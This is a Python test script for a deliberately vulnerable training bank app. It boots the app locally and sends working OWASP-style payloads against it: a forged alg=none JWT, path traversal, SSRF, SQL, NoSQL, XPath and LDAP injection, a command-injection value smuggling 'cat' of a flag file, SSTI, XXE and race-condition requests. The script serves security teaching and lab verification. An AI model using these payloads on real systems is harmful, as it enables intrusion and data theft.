#!/usr/bin/env python3
"""Automated exercise of representative vulnerabilities across all 10 OWASP
Top 10:2025 categories, run against a live instance of the app over real
HTTP. Boots the server itself, seeds a fresh database, runs every check, and
reports pass/fail per finding ID (matching docs/VULNERABILITY_MAPPING.md).

Usage:  python3 tests/test_vulns.py
"""
import base64
import concurrent.futures
import json
import os
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
BASE = "http://127.0.0.1:8091"
PASSED, FAILED = [], []


def call(method, path, body=None, headers=None, raw=None):
    data = raw if raw is not None else (json.dumps(body).encode() if body is not None else None)
    req = urllib.request.Request(BASE + path, data=data, method=method, headers=headers or {})
    if body is not None and raw is None:
        req.add_header("Content-Type", "application/json")
    try:
        r = urllib.request.urlopen(req, timeout=10)
        return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()


def check(finding_id, description, condition):
    if condition:
        PASSED.append(finding_id)
        print(f"[PASS] {finding_id}: {description}")
    else:
        FAILED.append(finding_id)
        print(f"[FAIL] {finding_id}: {description}")


def auth_header(email, password):
    status, body = call("POST", "/api/auth/login", {"email": email, "password": password})
    tok = json.loads(body)["token"]
    return {"Authorization": f"Bearer {tok}"}, json.loads(body)["user"]


def main():
    env = dict(os.environ, LAB_DATA_DIR=os.path.join(ROOT, "lab_data_test"), BIND_HOST="127.0.0.1",
               PORT="8091", VULNBANK_DEBUG="1", EMBED_INTERNAL_SERVICE="1")
    subprocess.run(["rm", "-rf", env["LAB_DATA_DIR"]])
    srv = subprocess.Popen(["python3", "run.py"], cwd=ROOT, env=env,
                            stdout=open(os.path.join(ROOT, "test_server.log"), "w"), stderr=subprocess.STDOUT)
    try:
        for _ in range(30):
            try:
                urllib.request.urlopen(BASE + "/api/health", timeout=1)
                break
            except Exception:
                time.sleep(0.3)
        run_checks()
    finally:
        srv.terminate()
        try:
            srv.wait(timeout=5)
        except subprocess.TimeoutExpired:
            srv.kill()

    print(f"\n{len(PASSED)} passed, {len(FAILED)} failed")
    if FAILED:
        print("FAILED:", ", ".join(FAILED))
        sys.exit(1)


def run_checks():
    alice, alice_user = auth_header("alice@vulnbank.test", "alice123")
    bob, bob_user = auth_header("bob@vulnbank.test", "bob123")

    # A01
    s, b = call("GET", "/api/accounts/1", headers=alice)
    check("A01-01", "IDOR on account lookup", s == 200 and "VB10000001" in b)

    s, b = call("GET", "/api/transactions/6", headers=alice)
    check("A01-02", "IDOR on transaction read", s == 200)

    h = base64.urlsafe_b64encode(json.dumps({"alg": "none"}).encode()).rstrip(b"=").decode()
    p = base64.urlsafe_b64encode(json.dumps({"sub": 1, "email": "admin@vulnbank.test", "role": "admin"}).encode()).rstrip(b"=").decode()
    s, b = call("GET", "/api/admin/users", headers={"Authorization": f"Bearer {h}.{p}."})
    check("A01-09", "JWT alg=none forged admin token", s == 200)

    s, b = call("GET", "/api/documents/download?file=../secrets/fake_secrets.txt", headers=alice)
    check("A01-07", "Path traversal in file download", s == 200 and "FLAG{path_traversal_lab_root}" in b)

    s, b = call("POST", "/api/documents/import-url", {"url": "http://internal-service:9100/internal/admin"}, headers=alice)
    check("A01-08", "SSRF via statement import", s == 200 and "FLAG{ssrf_internal_admin}" in b)

    # A02
    s, b = call("GET", "/debug/info")
    check("A02-04", "Debug endpoint exposes secrets", s == 200 and "jwt_secret" in b)

    s, b = call("GET", "/files/")
    check("A02-06", "Directory listing enabled", s == 200 and "backup_2025" in b)

    s, b = call("POST", "/api/auth/login", {"email": "test@vulnbank.test", "password": "test"})
    check("A02-07", "Default test credentials work", s == 200)

    # A03
    s, b = call("GET", "/api/supply/dependencies")
    check("A03-01", "Outdated dependency inventory exposed", s == 200 and "CVE-2018-1000656" in b)

    s, b = call("GET", "/api/supply/resolve?name=vb-internal-utils")
    check("A03-04", "Dependency confusion (untrusted mirror wins)", s == 200 and "untrusted" in b)

    # A04
    s, b = call("GET", "/api/crypto/info")
    check("A04-04", "Hardcoded JWT secret disclosed", s == 200 and "secret123" in b)

    s, b = call("POST", "/api/crypto/ecb-encrypt", {"plaintext": "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"})
    check("A04-07", "ECB mode reveals repeated blocks", s == 200 and json.loads(b)["repeated_blocks_detected"])

    # A05
    s, b = call("POST", "/api/auth/login", {"email": "x' OR 1=1--", "password": "whatever"})
    check("A05-01", "SQL injection login bypass", s == 200 and '"role": "admin"' in b)

    s, b = call("POST", "/api/injection/nosql/login", {"username": "admin", "password": {"$ne": "x"}})
    check("A05-04", "NoSQL injection auth bypass", s == 200 and json.loads(b).get("authenticated") is True)

    s, b = call("POST", "/api/injection/ping", {"host": "127.0.0.1; cat /opt/vulnbank/flag.txt"}, headers=alice)
    check("A05-05", "Command injection (sandboxed)", s == 200 and "FLAG{cmd_injection_simulated}" in b)

    s, b = call("GET", "/api/injection/ldap/lookup?uid=" + urllib.parse.quote("*)(ou=*"))
    check("A05-06", "LDAP injection widens search", s == 200 and len(json.loads(b)["results"]) > 1)

    s, b = call("POST", "/api/injection/render", {"template": "{{ config.jwt_secret }}"})
    check("A05-07", "SSTI leaks app context", s == 200 and "secret123" in b)

    xml = ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY x SYSTEM "/opt/vulnbank/flag_xxe.txt">]>'
           '<payment><amount>10</amount><note>&x;</note></payment>')
    s, b = call("POST", "/api/injection/xml/parse", raw=xml.encode(), headers={"Content-Type": "application/xml"})
    check("A05-10", "XXE resolves simulated external entity", s == 200 and "FLAG{xxe_simulated_file_read}" in b)

    # A06
    def redeem(_):
        return call("POST", "/api/rewards/redeem", {"code": "WELCOME10"}, headers=bob)[0]
    with concurrent.futures.ThreadPoolExecutor(10) as ex:
        results = list(ex.map(redeem, range(10)))
    check("A06-03", "Coupon redemption race condition", results.count(200) > 1)

    s, b = call("POST", "/api/transfers", {"from_account": alice_user["id"], "to_account_number": "VB10000003", "amount": -10}, headers=alice)
    check("A06-02", "Negative transfer amount accepted", s == 201)

    # A05 (new injection labs)
    s, b = call("POST", "/api/injection/xpath/login", {"user": "x", "password": "x' or '1'='1"})
    check("A05-13", "XPath injection auth bypass", s == 200 and "admin" in b)

    s, b = call("POST", "/api/injection/el/evaluate", {"expr": "${ config.jwt_secret }"})
    check("A05-14", "Expression Language injection leaks context", s == 200 and "secret123" in b)

    s, b = call("GET", "/api/injection/html/greeting?name=" + urllib.parse.quote("<h1>x</h1>"))
    check("A05-17", "HTML injection reflected unescaped", s == 200 and "<h1>x</h1>" in b)

    s, b = call("GET", "/api/injection/crlf/redirect?next=" + urllib.parse.quote("/x\r\nSet-Cookie: evil=1"))
    check("A05-16", "CRLF injection detected", s == 200 and json.loads(b).get("crlf_detected") is True)

    call("POST", "/api/injection/sql/profile-note", {"note": "%' UNION SELECT id,email,password FROM users-- "}, headers=alice)
    s, b = call("GET", "/api/injection/sql/profile-report", headers=alice)
    check("A05-12", "Second-order SQL injection", s == 200 and "admin@vulnbank.test" in b)

    # A04 (new crypto labs)
    s, b = call("POST", "/api/crypto/token-demo", {"purpose": "reset"})
    check("A04-09", "Insecure RNG token", s == 200 and "time.time" in b)

    s, b = call("GET", "/api/crypto/stored-cards", headers=alice)
    check("A04-10", "Missing encryption at rest", s == 200 and json.loads(b)["encrypted_at_rest"] is False)

    # A08
    s, b = call("POST", "/api/integrity/cart/serialize", {"amount": 10})
    check("A08-01", "Unsigned serialized draft token issued", s == 200 and "draft_token" in b)

    s, b = call("POST", "/api/integrity/webhook/payment", {"event": "payment.succeeded", "account_number": "VB10000002", "amount": 1})
    check("A08-05", "Webhook accepted without signature verification", s == 200 and json.loads(b)["signature_verified"] is False)

    # A09
    s, b = call("POST", "/api/logs/client-event", {"event": "forged\\n2099-01-01 actor=admin action=login_ok"})
    check("A09-08", "Log injection accepted", s == 200)

    s, b = call("GET", "/api/admin/alerts", headers=alice)
    is_403 = s == 403
    s2, b2 = auth_header("maria@vulnbank.test", "manager123")
    s3, b3 = call("GET", "/api/admin/alerts", headers=s2)
    check("A09-05", "No suspicious-activity alerting", s3 == 200 and json.loads(b3)["alerts"] == [])

    # A10
    s, b = call("GET", "/api/exceptions/divide?a=1&b=0")
    check("A10-01", "Unhandled exception returns stack trace", s == 500 and "trace" in b)

    s, b = call("GET", "/api/exceptions/fail-open")
    check("A10-03", "Fail-open authentication grants access on error", s == 200 and json.loads(b)["access"] == "granted")

    s, b = call("POST", "/api/exceptions/payment",
                {"from_account": alice_user["id"], "to_account_number": "VB10000003", "amount": 5, "fail_after_debit": True},
                headers=alice)
    check("A10-04", "Flaky payment leaves inconsistent ledger state", s == 502 and "debited_not_credited" in b)

    s, b = call("POST", "/api/lab/reset")
    check("META", "Lab reset endpoint works", s == 200)


if __name__ == "__main__":
    main()
